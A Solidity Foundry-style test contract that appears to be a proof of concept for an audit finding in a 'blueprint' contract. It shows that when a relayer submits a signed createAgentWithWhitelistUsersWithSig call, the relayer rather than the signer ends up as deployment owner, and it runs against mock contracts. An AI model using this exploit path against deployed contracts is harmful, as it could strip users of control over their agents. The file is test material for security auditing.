// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_351_L06_r1 is ExhibitHarness {
    MockERC721 nft;
    address signer;
    address relayer;
    uint256 constant TOKEN_ID = 1;
    bytes32 constant PID = bytes32(uint256(0x1234));
    string constant PROPOSAL = "proposal";
    string constant URL = "app.crestal.network";
    string constant UPDATED = "updated";

    function _setup() private {
        relayer = address(0xBEEF);
        nft = new MockERC721();
        nft.mint(signer, TOKEN_ID);
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(signer);
        blueprint.addPaymentAddress(address(mockToken));
        _impact("token_decimals", 18);
    }

    function exploit() internal override {
        (bytes memory sig, address signerAddr) = generateSignature(PID, PROPOSAL, URL);
        signer = signerAddr;
        _setup();
        vm.prank(relayer);
        bytes32 requestID = blueprint.createAgentWithWhitelistUsersWithSig(
            PID, PROPOSAL, workerAddress, URL, TOKEN_ID, sig
        );
        vm.prank(signer);
        vm.expectRevert("Only deployment owner can update config");
        blueprint.updateWorkerDeploymentConfig(address(mockToken), PID, requestID, UPDATED);
    }
}
